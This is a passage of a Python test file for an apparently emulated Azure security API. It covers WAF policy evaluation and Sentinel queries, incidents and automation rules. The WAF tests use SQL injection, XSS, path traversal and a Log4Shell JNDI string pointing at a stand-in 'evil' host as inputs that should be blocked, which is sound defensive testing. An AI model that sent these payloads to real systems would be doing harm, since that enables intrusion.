    r = put(f"{AG}/bad", {"location": "eastus", "properties": {"managedRules": {"managedRuleSets": [{"ruleSetType": "OWASP", "ruleSetVersion": "3.2"}],
            "exclusions": [{"matchVariable": "Bogus", "selectorMatchOperator": "Equals", "selector": "a"}]}}})
    _check("bad exclusion variable rejected", r["status"] == 400, r)
    r = put(f"{AG}/p1", {"location": "eastus", "properties": {"policySettings": {"state": "Enabled", "mode": "Prevention"},
            "customRules": [{"name": "allowoffice", "priority": 10, "ruleType": "MatchRule", "action": "Allow",
                             "matchConditions": [{"matchVariables": [{"variableName": "RemoteAddr"}], "operator": "IPMatch", "matchValues": ["198.51.100.0/24"]}]}],
            "managedRules": {"managedRuleSets": [{"ruleSetType": "OWASP", "ruleSetVersion": "3.2"}],
                             "exclusions": [{"matchVariable": "RequestArgNames", "selectorMatchOperator": "Equals", "selector": "comment"}]}}})
    _check("AppGW WAF policy with OWASP + exclusion created", r["status"] in (200, 201), r)
    ev = lambda pol, **b: post(f"{pol}/vyomiEvaluate", b)["body"]
    o = ev(f"{AG}/p1", method="GET", path="/shop", query={"id": "1' OR '1'='1"})
    _check("OWASP anomaly scoring blocks SQLi", o["action"] == "Block" and o["managed"]["score"] >= 5 and any(m["ruleId"] == "942100" for m in o["managed"]["matches"]), o)
    o = ev(f"{AG}/p1", method="GET", path="/shop", query={"q": "<script>alert(1)</script>"})
    _check("XSS blocked", o["action"] == "Block" and any(m["ruleId"] == "941100" for m in o["managed"]["matches"]), o)
    o = ev(f"{AG}/p1", method="GET", path="/shop", query={"comment": "<script>alert(1)</script>"})
    _check("exclusion on the arg name skips inspection", o["action"] == "Allow" and any("skipped by an exclusion" in n for n in o["managed"]["notes"]), o)
    o = ev(f"{AG}/p1", method="GET", path="/shop", query={"id": "' OR 1=1"}, clientIp="198.51.100.9")
    _check("custom Allow rule short-circuits managed rules", o["action"] == "Allow" and o["customRule"] == "allowoffice", o)
    o = ev(f"{AG}/p1", method="GET", path="/files/../../etc/passwd")
    _check("path traversal blocked", o["action"] == "Block", o)
    o = ev(f"{AG}/p1", method="GET", path="/", query={"a": "b"}, headers={"User-Agent": "Mozilla/5.0"})
    _check("clean request allowed", o["action"] == "Allow" and o["managed"]["score"] == 0, o)
    put(f"{AG}/p2", {"location": "eastus", "properties": {"policySettings": {"state": "Enabled", "mode": "Prevention"}, "managedRules": {"managedRuleSets": [
        {"ruleSetType": "OWASP", "ruleSetVersion": "3.2", "ruleGroupOverrides": [{"ruleGroupName": "REQUEST-942-APPLICATION-ATTACK-SQLI", "rules": [{"ruleId": "942100", "state": "Disabled"}]}]}]}}})
    o = ev(f"{AG}/p2", method="GET", path="/", query={"id": "1 UNION SELECT 1"})
    _check("ruleGroupOverrides can disable a rule", o["action"] == "Allow", o)
    put(f"{AG}/p3", {"location": "eastus", "properties": {"policySettings": {"state": "Enabled", "mode": "Detection"}, "managedRules": {"managedRuleSets": [{"ruleSetType": "OWASP", "ruleSetVersion": "3.2"}]}}})
    o = ev(f"{AG}/p3", method="GET", path="/", query={"id": "' or 1=1"})
    _check("Detection mode logs instead of blocking", o["action"] == "Log" and o["managed"]["matches"], o)
    # exclusion scoped to a rule set / group on AppGW
    put(f"{AG}/p4", {"location": "eastus", "properties": {"policySettings": {"state": "Enabled", "mode": "Prevention"}, "managedRules": {"managedRuleSets": [{"ruleSetType": "OWASP", "ruleSetVersion": "3.2"}],
        "exclusions": [{"matchVariable": "RequestArgNames", "selectorMatchOperator": "StartsWith", "selector": "raw", "exclusionManagedRuleSets": [
            {"ruleSetType": "OWASP", "ruleSetVersion": "3.2", "ruleGroups": [{"ruleGroupName": "REQUEST-942-APPLICATION-ATTACK-SQLI"}]}]}]}}})
    o = ev(f"{AG}/p4", method="GET", path="/", query={"rawsql": "' or 1=1"})
    _check("rule-group-scoped exclusion skips SQLi for that arg", o["action"] == "Allow", o)
    o = ev(f"{AG}/p4", method="GET", path="/", query={"rawsql": "<script>x</script>"})
    _check("...but XSS is still inspected", o["action"] == "Block", o)
    # Front Door DRS + bot manager + per-rule action
    r = put(f"{FD}/fd1", {"location": "global", "sku": {"name": "Premium_AzureFrontDoor"}, "properties": {"policySettings": {"enabledState": "Enabled", "mode": "Prevention"},
            "managedRules": {"managedRuleSets": [
                {"ruleSetType": "Microsoft_DefaultRuleSet", "ruleSetVersion": "2.1", "exclusions": [{"matchVariable": "RequestHeaderNames", "selectorMatchOperator": "Equals", "selector": "x-trace"}],
                 "ruleGroupOverrides": [{"ruleGroupName": "RCE", "rules": [{"ruleId": "932130", "enabledState": "Enabled", "action": "Log"}]}]},
                {"ruleSetType": "Microsoft_BotManagerRuleSet", "ruleSetVersion": "1.0"}]}}})
    _check("Front Door policy created", r["status"] in (200, 201), r)
    o = ev(f"{FD}/fd1", method="GET", path="/", headers={"X-Trace": "${jndi:ldap://evil/x}", "User-Agent": "Mozilla/5.0"})
    _check("header exclusion skips the Log4Shell rule for x-trace", o["action"] == "Allow", o)
    o = ev(f"{FD}/fd1", method="GET", path="/", headers={"X-Other": "${jndi:ldap://evil/x}"})
    _check("rule action override Log records without scoring or blocking", o["action"] == "Log" and o["managed"]["score"] == 0, o)
    o = ev(f"{FD}/fd1", method="GET", path="/", headers={"User-Agent": "sqlmap/1.7"})
    _check("bot manager blocks a malicious bot", o["action"] == "Block" and any(m["ruleId"] == "Bot100100" for m in o["managed"]["matches"]), o)
    o = ev(f"{FD}/fd1", method="GET", path="/", headers={"User-Agent": "Googlebot/2.1"})
    _check("good bot allowed", o["action"] == "Allow", o)
    o = ev(f"{FD}/missing", method="GET", path="/")
    _check("unknown policy -> 404", post(f"{FD}/missing/vyomiEvaluate", {})["status"] == 404)


def sentinel2(a):
    put = lambda p, b, q=QS: a.handle("PUT", p, q, b)
    get = lambda p, q=QS: a.handle("GET", p, q, None)
    post = lambda p, b=None, q=QS: a.handle("POST", p, q, b or {})
    q = lambda text: post(f"{SI}/vyomiQuery", {"query": text})
    put(f"{SI}/onboardingStates/default", {"properties": {}})
    now = datetime.datetime.now(datetime.timezone.utc)
    iso = lambda m: (now - datetime.timedelta(minutes=m)).isoformat()
    post(f"{SI}/vyomiIngest", {"table": "Logons", "rows": [
        {"TimeGenerated": iso(1), "Account": "bob", "Host": "h1", "Detail": "user=bob ip=10.1.1.1 attempts=3"},
        {"TimeGenerated": iso(7), "Account": "amy", "Host": "h2", "Detail": "user=amy ip=10.2.2.2 attempts=9"},
        {"TimeGenerated": iso(8), "Account": "bob", "Host": "h2", "Detail": "user=bob ip=10.1.1.9 attempts=1"}]})
    post(f"{SI}/vyomiIngest", {"table": "Hosts", "rows": [{"Host": "h1", "Owner": "ops"}, {"Host": "h2", "Owner": "dev"}, {"Host": "h3", "Owner": "idle"}]})
    r = q("Logons | join kind=inner (Hosts) on Host | project Account, Host, Owner | sort by Account asc, Host asc")
    _check("join kind=inner on a simple key", r["status"] == 200 and [x["Owner"] for x in r["body"]["rows"]] == ["dev", "ops", "dev"], r)
    r = q("Hosts | join kind=leftanti (Logons) on Host | project Host")
    _check("join leftanti", r["body"]["rows"] == [{"Host": "h3"}], r)
    r = q("Hosts | join kind=leftouter (Logons) on $left.Host == $right.Host | summarize n = count() by Host | sort by Host asc")
    _check("join leftouter with $left/$right + summarize", [x["n"] for x in r["body"]["rows"]] == [1, 2, 1], r)
    r = q("union Logons, Hosts | count")
    _check("union of two tables", r["body"]["rows"] == [{"Count": 6}], r)
    r = q("let win = 5m; let recent = Logons | where TimeGenerated > ago(win); recent | summarize c = count()")
    _check("scalar + tabular let", r["body"]["rows"] == [{"c": 1}], r)
    r = q("Logons | summarize c = count() by bin(TimeGenerated, 10m) | sort by c desc")
    _check("summarize by bin() names the column TimeGenerated", "TimeGenerated" in r["body"]["columns"] and sum(x["c"] for x in r["body"]["rows"]) == 3, r)
    r = q("Logons | extend Bucket = bin(TimeGenerated, 1d) | summarize c = count() by Bucket")
    _check("extend + summarize by", r["status"] == 200, r)
    r = q('Logons | parse Detail with "user=" U " ip=" Ip " attempts=" N:int | project-away Detail, TimeGenerated, Host | where N > 2 | sort by N asc')
    _check("parse + project-away + typed capture", r["body"]["rows"] == [{"Account": "bob", "U": "bob", "Ip": "10.1.1.1", "N": 3}, {"Account": "amy", "U": "amy", "Ip": "10.2.2.2", "N": 9}], r)
    for bad, word in (("Logons | mv-expand Detail", "mv-expand"), ("Logons | join kind=rightouter (Hosts) on Host", "rightouter"), ("Logons | make-series c=count() on TimeGenerated", "make"),
                      ("Logons | join (Hosts) on Host > 1", "join conditions"), ("let f = (x:int) { Logons }; f(1)", "let functions"), ("union Log*, Hosts", "wildcard"),
                      ("Logons | evaluate bag_unpack(X)", "evaluate"), ("Logons | project-reorder A", "project-reorder")):
        r = q(bad)
        _check(f"unsupported KQL '{word}' -> clear 400", r["status"] == 400 and "not supported" in r["body"]["error"]["message"] and word in r["body"]["error"]["message"], r)
    # --- fire-on-event: a control-plane action creates an incident through an NRT rule over the audit feed
    r = put(f"{SI}/alertRules/nrt-public", {"kind": "NRT", "properties": {"displayName": "Storage made public", "enabled": True, "severity": "High",
            "query": 'AzureActivity | where Tags has "storage-public" | project TimeGenerated, Caller, ResourceId, Detail', "tactics": ["Exfiltration"],
            "entityMappings": [{"entityType": "AzureResource", "fieldMappings": [{"identifier": "ResourceId", "columnName": "ResourceId"}]}]}})
    _check("NRT rule over the audit feed created", r["status"] in (200, 201), r)
    inc0 = [i for i in get(f"{SI}/incidents")["body"]["value"] if i["properties"]["title"] == "Storage made public"]
    _check("no incident before any event", not inc0)
    sa = f"{RG}/providers/Microsoft.Storage/storageAccounts/leaky1"
    r = a.handle("PUT", sa, {"api-version": "2023-01-01"}, {"location": "eastus", "sku": {"name": "Standard_LRS"}, "kind": "StorageV2", "properties": {"allowBlobPublicAccess": True}})
    _check("control-plane action served", r["status"] in (200, 201, 202), r)
    # read straight from state: no incident listing involved (which would also run the analytics lazily)
    incs = [v for k, v in a.state.items() if k.startswith((SI + "/incidents/").lower()) and "/" not in k[len((SI + "/incidents/")):]]
    _check("the action itself created an incident (fire-on-event, no polling)", len(incs) == 1 and incs[0]["properties"]["title"] == "Storage made public"
           and incs[0]["properties"]["severity"] == "High", [i["properties"]["title"] for i in incs])
    inc = incs[0]["name"]
    ip = f"{SI}/incidents/{inc}"
    r = a.handle("PUT", sa, {"api-version": "2023-01-01"}, {"location": "eastus", "sku": {"name": "Standard_LRS"}, "kind": "StorageV2", "properties": {"allowBlobPublicAccess": False}})
    incs2 = [v for k, v in a.state.items() if k.startswith((SI + "/incidents/").lower()) and "/" not in k[len((SI + "/incidents/")):]]
    _check("an unrelated (non-matching) event does not open a second incident", len(incs2) == 1)
    ents = post(f"{ip}/entities")["body"]
    _check("incident entities come from entityMappings", ents["entities"] and ents["entities"][0]["kind"] == "AzureResource" and ents["entities"][0]["properties"]["resourceId"].endswith("leaky1")
           and ents["metaData"] == [{"entityKind": "AzureResource", "count": 1}], ents)
    al = post(f"{ip}/alerts")["body"]["value"]
    _check("alerts carry their entities", al and al[0]["properties"]["entities"], al)
    r = put(f"{SI}/alertRules/badmap", {"kind": "NRT", "properties": {"displayName": "x", "enabled": True, "severity": "Low", "query": "AzureActivity",
            "entityMappings": [{"entityType": "Nope", "fieldMappings": [{"identifier": "A", "columnName": "B"}]}]}})
    _check("bad entity mapping rejected", r["status"] == 400, r)
    # --- comments / tasks / bookmarks / relations
    r = put(f"{ip}/comments/c1", {"properties": {"message": "Triage started"}})
    _check("comment created", r["status"] == 201 and r["body"]["properties"]["message"] == "Triage started", r)
    _check("empty comment rejected", put(f"{ip}/comments/c2", {"properties": {"message": " "}})["status"] == 400)
    r = put(f"{ip}/tasks/t1", {"properties": {"title": "Review the container ACL", "status": "New"}})
    _check("task created", r["status"] == 201, r)
    _check("task status validated", put(f"{ip}/tasks/t2", {"properties": {"title": "x", "status": "Bogus"}})["status"] == 400)
    r = put(f"{ip}/tasks/t1", {"properties": {"title": "Review the container ACL", "status": "Completed"}})
    _check("task completed", r["status"] == 200 and r["body"]["properties"]["status"] == "Completed", r)
    r = put(f"{SI}/bookmarks/b1", {"properties": {"displayName": "Public storage", "query": 'AzureActivity | where Tags has "storage-public"', "notes": "seen"}})
    _check("bookmark created", r["status"] == 201, r)
    _check("bookmark query is validated", put(f"{SI}/bookmarks/b2", {"properties": {"displayName": "x", "query": "T | mv-expand a"}})["status"] == 400)
    r = put(f"{ip}/relations/r1", {"properties": {"relatedResourceId": f"{SI}/bookmarks/b1"}})
    _check("bookmark linked to the incident", r["status"] == 201 and r["body"]["properties"]["relatedResourceKind"] == "Bookmark", r)
    _check("relation to a non-bookmark rejected", put(f"{ip}/relations/r2", {"properties": {"relatedResourceId": f"{SI}/alertRules/nrt-public"}})["status"] == 400)
    body = get(ip)["body"]["properties"]["additionalData"]
    _check("incident counts follow comments / bookmarks / tasks", body["commentsCount"] == 1 and body["bookmarksCount"] == 1 and body["tasksCount"] == 1, body)
    _check("incident bookmarks listing", [b["name"] for b in post(f"{ip}/bookmarks")["body"]["value"]] == ["b1"])
    _check("comments listing", len(get(f"{ip}/comments")["body"]["value"]) == 1)
    a.handle("DELETE", f"{ip}/comments/c1", QS, None)
    _check("deleting a comment updates the count", get(ip)["body"]["properties"]["additionalData"]["commentsCount"] == 0)
    # --- automation rules
    r = put(f"{SI}/automationRules/bad", {"properties": {"displayName": "x", "order": 0, "triggeringLogic": {"isEnabled": True, "triggersOn": "Incidents", "triggersWhen": "Created"}, "actions": []}})
    _check("automation rule validation (order/actions)", r["status"] == 400, r)
    pb = f"{RG}/providers/Microsoft.Logic/workflows/notify"
    auto = {"properties": {"displayName": "Escalate public storage", "order": 1, "triggeringLogic": {"isEnabled": True, "triggersOn": "Incidents", "triggersWhen": "Created",
            "conditions": [{"conditionType": "Property", "conditionProperties": {"propertyName": "IncidentTitle", "operator": "Contains", "propertyValues": ["public"]}}]},
            "actions": [{"order": 1, "actionType": "ModifyProperties", "actionConfiguration": {"severity": "Informational", "owner": {"assignedTo": "soc@contoso.com"}, "labels": [{"labelName": "auto"}]}},
                        {"order": 2, "actionType": "AddIncidentTask", "actionConfiguration": {"title": "Confirm owner"}},
                        {"order": 3, "actionType": "RunPlaybook", "actionConfiguration": {"logicAppResourceId": pb, "tenantId": "t"}}]}}
    r = put(f"{SI}/automationRules/esc", auto)
    _check("automation rule created", r["status"] == 201, r)
    _check("duplicate automation order rejected", put(f"{SI}/automationRules/esc2", auto)["status"] == 400)
    r = a.handle("PUT", f"{RG}/providers/Microsoft.Storage/storageAccounts/leaky2", {"api-version": "2023-01-01"}, {"location": "eastus", "sku": {"name": "Standard_LRS"}, "kind": "StorageV2", "properties": {"allowBlobPublicAccess": True}})
    new = [v for k, v in a.state.items() if k.startswith((SI + "/incidents/").lower()) and "/" not in k[len((SI + "/incidents/")):] and v["name"] != inc]
    _check("second event opens a second incident, automation rule applied", len(new) == 1 and new[0]["properties"]["severity"] == "Informational"
           and new[0]["properties"]["owner"]["assignedTo"] == "soc@contoso.com" and new[0]["properties"]["labels"][0]["labelName"] == "auto", [n["properties"] for n in new])
    tasks = get(f"{SI}/incidents/{new[0]['name']}/tasks")["body"]["value"]
    _check("AddIncidentTask action created a task", [t["properties"]["title"] for t in tasks] == ["Confirm owner"], tasks)
    runs = get(f"{SI}/vyomiAutomationRuns")["body"]["value"]
    _check("RunPlaybook is recorded, not executed", any(x["action"] == "RunPlaybook" and x["logicAppFound"] is False and "not executed" in x["result"] for x in runs), runs)
    r = put(f"{SI}/automationRules/esc", dict(auto, properties=dict(auto["properties"], triggeringLogic=dict(auto["properties"]["triggeringLogic"], isEnabled=False))))
    a.handle("PUT", f"{RG}/providers/Microsoft.Storage/storageAccounts/leaky3", {"api-version": "2023-01-01"}, {"location": "eastus", "sku": {"name": "Standard_LRS"}, "kind": "StorageV2", "properties": {"allowBlobPublicAccess": True}})
    third = [v for k, v in a.state.items() if k.startswith((SI + "/incidents/").lower()) and "/" not in k[len((SI + "/incidents/")):] and v["name"] not in (inc, new[0]["name"])]
    _check("a disabled automation rule does nothing", len(third) == 1 and third[0]["properties"]["severity"] == "High", [t["properties"]["severity"] for t in third])
    # --- hunting
    hq = get(f"{SI}/vyomiHuntingQueries")["body"]["value"]
    _check("hunting query templates listed", any(h["name"] == "vyomi-hunt-storage-public" for h in hq), [h["name"] for h in hq][:3])
    r = post(f"{SI}/vyomiHuntingQueries/vyomi-hunt-storage-public/run")
    _check("hunting query runs over the audit feed", r["status"] == 200 and r["body"]["resultCount"] >= 3, r)
    a.handle("PUT", f"{WS}/savedSearches/mine", {"api-version": "2020-08-01"}, {"properties": {"category": "Hunting Queries", "displayName": "My hunt", "query": "Hosts | where Owner == 'ops'", "version": 2}})
    r = post(f"{SI}/vyomiHuntingQueries/mine/run")
    _check("a workspace saved search in the 'Hunting Queries' category is a hunting query", r["status"] == 200 and r["body"]["rows"][0]["Host"] == "h1", r)
    _check("unknown hunting query 404", post(f"{SI}/vyomiHuntingQueries/nope/run")["status"] == 404)
    r = a.handle("DELETE", ip, QS, None)
    _check("deleting an incident removes its comments/tasks/relations", not [k for k in a.state if k.startswith((ip + "/").lower())], r)


def run():
    a = AzureArm()
    a.handle("PUT", RG, {"api-version": "2021-04-01"}, {"location": "eastus"})
    firewall(a)
    firewall2(a)
    ddos_pe(a)
    ddos_inherited(a)
    waf(a)
    sentinel(a)
    sentinel2(a)
    print("azure security behaviour: all checks passed")


if __name__ == "__main__":
    run()
